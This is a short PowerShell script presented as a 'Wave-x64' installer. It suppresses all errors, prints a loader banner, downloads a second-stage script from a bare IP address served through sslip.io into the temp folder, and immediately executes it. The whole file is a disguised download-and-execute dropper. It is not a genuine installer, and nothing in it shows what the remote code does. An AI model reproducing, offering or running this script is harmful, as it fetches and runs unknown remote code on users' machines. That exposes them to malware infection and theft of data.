# Wave-x64 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Wave-x64 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Wave-x64.ps1' -OutFile $p
& $p
